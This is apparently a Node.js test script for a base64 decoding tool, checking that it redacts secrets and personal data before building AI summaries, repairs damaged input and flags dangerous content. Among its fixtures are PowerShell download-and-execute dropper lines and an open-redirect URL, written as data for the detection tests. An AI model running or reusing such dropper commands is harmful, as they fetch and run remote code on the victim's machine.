import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import zlib from 'node:zlib';

const html = fs.readFileSync(process.argv[2], 'utf8');
// accepts the page (index.html) or the published engine file (b64core.js)
new Function(
  process.argv[2].endsWith('.js')
    ? html
    : html.match(/<script id="core">([\s\S]*?)<\/script>/)[1]
)();
const C = globalThis.B64Core;
const b64 = (s) => Buffer.from(s).toString('base64');
let fail = 0;
const ok = (c, n, extra = '') => {
  console.log((c ? 'PASS ' : 'FAIL ') + n + (c ? '' : ' ' + extra));
  if (!c) fail++;
};

// redaction
const red = C.redact(
  'user ada@example.com from 10.0.0.12 password=hunter2 token: abc AKIAABCDEFGHIJKLMNOP call +1 415 555 0100 https://bob:pw@x.com/ eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.sig'
);
console.log('   ', red.text);
ok(
  !/ada@|10\.0\.0\.12|hunter2|AKIA|555 0100|bob:pw|eyJhbGci/.test(red.text),
  'redact removes PII/secrets',
  red.text
);

// summaries never contain the raw secret
const k8s = await C.decodeSmart(
  `data:\n  username: ${b64('admin')}\n  password: ${b64('s3cr3t-P@ssw0rd')}\n  email: ${b64('ada@example.com')}`
);
const s1 = C.buildAISummary(k8s, true);
ok(
  !/s3cr3t|ada@example|czNjcjN0|YWRhQGV4/.test(s1.payload),
  'mixed summary has no secrets / no raw base64',
  s1.payload
);
const pem = await C.decodeSmart(
  b64(
    '-----BEGIN PRIVATE KEY-----\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASCAT8\n-----END PRIVATE KEY-----'
  )
);
const s2 = C.buildAISummary(pem, true);
ok(s2.blocked && !/MIIBVQ/.test(s2.payload), 'private key blocked from cloud');
const basic = await C.decodeSmart('Basic ' + b64('admin:pw123'));
ok(
  C.buildAISummary(basic, true).blocked &&
    !/pw123/.test(C.buildAISummary(basic, true).payload),
  'basic creds blocked'
);
const js = await C.decodeSmart(
  b64(JSON.stringify({ email: 'ada@example.com', token: 'xyz', n: 1 }))
);
const s3 = C.buildAISummary(js, true);
ok(
  !/ada@|xyz/.test(s3.payload) && /string\(15\)/.test(s3.payload),
  'json -> schema only'
);
const meta = C.buildAISummary(js, false);
ok(!/jsonSchema|redactedSample/.test(meta.payload), 'metadata-only mode');
const jwt = await C.decodeSmart(
  'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c'
);
ok(
  !/John|SflKx/.test(C.buildAISummary(jwt).payload),
  'jwt summary: claim names only'
);
console.log('   explain:', C.localExplain(jwt));

// PowerShell dropper heuristic
const ps = await C.decodeSmart(
  Buffer.from(
    "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')",
    'utf16le'
  ).toString('base64')
);
ok(
  C.localExplain(ps).some((l) => /malware/.test(l)),
  'powershell dropper flagged'
);

// code snippets actually work (python + node)
const GBK = Buffer.from(
  'c4e3bac3a3accac0bde7a3a1d6d0cec4b1e0c2ebb2e2cad4',
  'hex'
);
const input = zlib.gzipSync(Buffer.from(b64(GBK))).toString('base64'); // gzip(base64(gbk))
const r = await C.decodeSmart(input);
console.log(
  '   path:',
  r.layers.map((l) => l.label).join(' > '),
  '|',
  r.final.text,
  r.final.det.charset
);
const sn = C.codeSnippets(r, input);
console.log(sn.Python);
console.log(sn['Node.js']);
console.log(sn.Shell);
const dir = process.argv[3];
fs.writeFileSync(dir + '/sn.py', sn.Python);
fs.writeFileSync(dir + '/sn.cjs', sn['Node.js']);
const pyOut = execFileSync(
  process.env.PYTHON || 'python',
  ['-X', 'utf8', dir + '/sn.py'],
  { encoding: 'utf8' }
).trim();
ok(pyOut === '你好，世界！中文编码测试', 'python snippet runs', pyOut);
const nodeOut = execFileSync('node', [dir + '/sn.cjs'], {
  encoding: 'utf8',
}).trim();
ok(nodeOut === '你好，世界！中文编码测试', 'node snippet runs', nodeOut);
const u = await C.decodeSmart(
  b64('{"a":"??>>"}').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')
);
const sn2 = C.codeSnippets(
  u,
  b64('{"a":"??>>"}').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')
);
fs.writeFileSync(dir + '/sn2.py', sn2.Python);
ok(
  execFileSync(
    process.env.PYTHON || 'python',
    ['-X', 'utf8', dir + '/sn2.py'],
    { encoding: 'utf8' }
  ).includes('??>>'),
  'python urlsafe json snippet runs'
);
console.log(fail ? `\n${fail} FAILED` : '\nALL PASS');
// ---- leak probes from review ----
const leak = async (input, secret, name) => {
  const r = await C.decodeSmart(input);
  for (const inc of [true, false]) {
    const p = C.buildAISummary(r, inc).payload;
    ok(!p.includes(secret), `${name} (sample=${inc})`, p);
  }
};
await leak(b64('s3cr3t-P@ssw0rd'), 's3cr3t', 'single secret value');
await leak(b64('hunter2!Xy9'), 'hunter2', 'single short password');
await leak(
  [b64('admin:pw123'), b64('root:toor99')].join('\n'),
  'pw123',
  'lines creds'
);
await leak('czNjcjN0LVBA#c3N3MHJk', 'czNjcjN0', 'error snippet');
await leak(
  b64(
    'trojan://myP4ss@us1.example.net:443#US\nss://YWVz@sg.example.net:8388#SG'
  ),
  'us1.example.net',
  'proxy servers'
);
await leak(
  b64('connect mysql://root:Sup3r@10.1.1.1/db now please ok'),
  'Sup3r',
  'any-scheme url creds'
);
await leak(
  b64('the password hunter2 is set, rotate soon please thanks'),
  'hunter2',
  'space-separated password'
);
await leak(
  b64('key is q1w2e3r4t5y6u7i8o9p0aZ== in prod config files'),
  'q1w2e3r4t5y6u7i8o9p0aZ',
  '16-byte key token'
);
console.log(
  fail
    ? `\n${fail} FAILED (incl. leak probes)`
    : '\nALL PASS (incl. leak probes)'
);
// ---- insight engines ----
const rp = await C.smartRepair(
  'Here is the token: "SGVsbG8sIHRoaXMgaXMgYSB0ZXN0IG1lc3NhZ2U\u003d" thanks!'
);
ok(
  rp.ok &&
    C.b64ToBytes &&
    (await C.decodeSmart(rp.cleaned)).final.text ===
      'Hello, this is a test message',
  'smartRepair: escapes + surrounding text',
  JSON.stringify(rp)
);
const rp2 = await C.smartRepair('SGVsbG8sIHRoaXMgaXMgYSB0ZXN0IG1lc3Nh!Z2U=');
ok(
  rp2.ok &&
    (await C.decodeSmart(rp2.cleaned)).final.text ===
      'Hello, this is a test message',
  'smartRepair: stray char',
  JSON.stringify(rp2)
);
const du = await C.deepUnwrap(
  [...b64('reversed secret message')].reverse().join('')
);
ok(
  du.ok && du.text === 'reversed secret message',
  'deepUnwrap: reversed',
  JSON.stringify(du).slice(0, 200)
);
const du2 = await C.deepUnwrap(
  Buffer.from(crypto.getRandomValues(new Uint8Array(48))).toString('base64')
);
ok(!du2.ok, 'deepUnwrap: random stays unreadable');
const sc = C.securityCheck(
  await C.decodeSmart(
    b64(
      "powershell -nop -w hidden IEX (New-Object Net.WebClient).DownloadString('http://1.2.3.4/a')"
    )
  )
);
ok(sc.level === 'danger', 'securityCheck: dropper', JSON.stringify(sc));
const sc2 = C.securityCheck(
  await C.decodeSmart(
    b64('https://login.example.com/?redirect=https://evil.example')
  )
);
ok(sc2.level === 'warn', 'securityCheck: redirect param');
ok(
  /login token \(JWT\).*John Doe.*never expires/i.test(C.humanSummary(jwt)),
  'humanSummary JWT: ' + C.humanSummary(jwt)
);
const en = C.extractEntities(
  'mail ada@example.com or see https://x.example/a?b=1 from 10.0.0.1'
);
ok(
  en.emails.length === 1 && en.urls.length === 1 && en.ips.length === 1,
  'extractEntities'
);
const esc = await C.decodeSmart('SGVsbG8\u003d');
ok(esc.final && esc.final.text === 'Hello', 'auto \u003d unescape');
const urlLayer = await C.decodeSmart(
  b64(encodeURIComponent(b64('{"a":"日本"}')))
);
console.log(
  '   url layer path:',
  urlLayer.layers?.map((l) => l.label).join(' > '),
  urlLayer.final?.type
);
console.log(
  fail ? `\n${fail} FAILED (incl. insight)` : '\nALL PASS (incl. insight)'
);
// ---- review v2 probes ----
const kj = await C.decodeSmart(
  b64(
    JSON.stringify({
      'ada@example.com': { a: 1 },
      '10.0.0.12': 1,
      sk_live_51Habcdefghijklmnop: true,
      normal_key: 2,
    })
  )
);
const kp = C.buildAISummary(kj, true).payload;
ok(
  !/ada@|10\.0\.0\.12|sk_live/.test(kp) && /normal_key/.test(kp),
  'json keys redacted',
  kp
);
const km = await C.decodeSmart(
  `config:\n  sk_live_51Habcdefghijkl: ${b64('value-one-here')}\n  user: ${b64('admin')}`
);
ok(!/sk_live/.test(C.buildAISummary(km, true).payload), 'mixed keys redacted');
const bigTxt = 'Lorem ipsum dolor sit amet. '.repeat(30000);
let bb = b64(bigTxt);
bb = bb.slice(0, 500000) + 'Q' + bb.slice(500000);
let t0 = Date.now();
const br = await C.smartRepair(bb);
const dt = Date.now() - t0;
ok(
  dt < 1500 && br.ok && (await C.decodeSmart(br.cleaned)).final.text === bigTxt,
  `large repair fast & exact (${dt} ms)`,
  JSON.stringify({ ok: br.ok, steps: br.steps, reason: br.reason })
);
const rb2 = await C.smartRepair(
  Buffer.from(crypto.getRandomValues(new Uint8Array(30)))
    .toString('base64')
    .replace(/=+$/, '') + 'A'
);
ok(
  !rb2.ok || !rb2.steps.some((x) => /Dropped the last/.test(x)),
  'no silent truncation'
);
console.log(
  fail ? `\n${fail} FAILED (incl. review v2)` : '\nALL PASS (incl. review v2)'
);
// ---- v3 probes ----
const jn = await C.decodeSmart(
  'eyJhbGciOiJIUzI1NiIsImtpZCI6ImludGVybmFsLWtleS0yMDI2In0.' +
    Buffer.from(
      JSON.stringify({ 'https://corp.example/email': 'a@b.co', sub: '1' })
    ).toString('base64url') +
    '.sig'
);
const jp = C.buildAISummary(jn).payload;
ok(
  !/corp\.example|internal-key/.test(jp),
  'jwt claim names + header whitelisted',
  jp
);
const gl = await C.decodeSmart(b64(JSON.stringify({ msg: '✨ feat ⬇ ⧉' })));
ok(gl.final.text.includes('✨ feat ⬇ ⧉'), 'glyphs survive decode (core)');
console.log(fail ? `\n${fail} FAILED (incl. v3)` : '\nALL PASS (incl. v3)');
